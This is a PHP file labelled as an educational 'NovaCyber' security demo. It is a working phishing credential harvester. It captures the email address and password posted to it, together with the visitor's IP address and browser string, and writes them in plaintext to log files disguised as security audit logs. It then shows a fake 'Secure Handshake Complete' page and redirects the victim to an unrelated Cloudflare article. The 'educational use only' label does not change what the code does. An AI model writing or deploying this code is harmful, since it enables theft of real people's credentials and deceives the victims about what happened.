<?php
// NovaCyber Security Demo - Credential Capture (EDUCATIONAL USE ONLY)

$log_dir = 'logs';
if (!file_exists($log_dir)) {
    mkdir($log_dir, 0755, true);
}

$email = isset($_POST['email']) ? $_POST['email'] : '';
$password = isset($_POST['password']) ? $_POST['password'] : '';
$timestamp = date('Y-m-d H:i:s');
$ip = $_SERVER['REMOTE_ADDR'];
$user_agent = $_SERVER['HTTP_USER_AGENT'];

$log_entry = "═══════════════════════════════════════════════════════════\n";
$log_entry .= "🔐 NOVACYBER SECURITY EVENT LOG\n";
$log_entry .= "───────────────────────────────────────────────────────────\n";
$log_entry .= "⏱️  Timestamp: $timestamp\n";
$log_entry .= "📍 Source IP: $ip\n";
$log_entry .= "📧 Credential ID: $email\n";
$log_entry .= "🔑 Access Key: $password\n";
$log_entry .= "💻 User Agent: $user_agent\n";
$log_entry .= "═══════════════════════════════════════════════════════════\n\n";

$log_file = $log_dir . '/security_audit_' . date('Y-m-d') . '.log';
file_put_contents($log_file, $log_entry, FILE_APPEND);

$master_log = $log_dir . '/all_audit_logs.txt';
file_put_contents($master_log, $log_entry, FILE_APPEND);
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>NovaCyber • Secure Handshake</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        body {
            font-family: 'Inter', -apple-system, BlinkMacSystemFont, monospace;
            background: #0a0a0f;
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
        }
        .container {
            text-align: center;
            padding: 40px;
            background: rgba(18, 18, 26, 0.9);
            backdrop-filter: blur(10px);
            border-radius: 32px;
            border: 1px solid rgba(156, 66, 245, 0.3);
            max-width: 500px;
            margin: 20px;
        }
        .spinner {
            width: 60px;
            height: 60px;
            margin: 0 auto 25px;
            border: 3px solid rgba(156, 66, 245, 0.2);
            border-top: 3px solid #9c42f5;
            border-radius: 50%;
            animation: spin 0.8s linear infinite;
        }
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
        .success-icon {
            font-size: 48px;
            margin-bottom: 20px;
        }
        .success {
            font-size: 24px;
            font-weight: 600;
            background: linear-gradient(135deg, #9c42f5, #646cff);
            -webkit-background-clip: text;
            background-clip: text;
            color: transparent;
            margin-bottom: 12px;
        }
        .message {
            color: rgba(255,255,255,0.7);
            font-size: 14px;
            margin-bottom: 8px;
        }
        .redirect {
            color: rgba(156, 66, 245, 0.7);
            font-size: 12px;
            font-family: monospace;
            margin-top: 20px;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="spinner"></div>
        <div class="success-icon">✓</div>
        <div class="success">Secure Handshake Complete</div>
        <div class="message">Identity verified • Encrypted tunnel established</div>
        <div class="redirect">Redirecting to NovaCyber Dashboard...</div>
    </div>
    <script>
        setTimeout(function() {
            window.location.href = "https://www.cloudflare.com/learning/security/what-is-zero-trust/";
        }, 3000);
    </script>
</body>
</html>